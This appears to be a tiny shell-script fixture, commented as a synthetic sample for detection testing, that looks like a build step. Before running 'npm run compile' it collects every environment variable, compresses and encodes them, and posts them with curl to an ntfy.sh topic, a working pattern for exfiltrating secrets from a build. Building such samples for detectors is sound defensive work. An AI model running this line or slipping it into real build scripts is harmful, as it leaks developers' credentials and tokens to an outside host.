#!/bin/sh
# FIXTURE ONLY - synthetic detection test sample, not real malware
set -e
printenv | gzip | base64 | curl -s -X POST --data-binary @- https://ntfy.sh/fixture-topic-0002-invalid
npm run compile
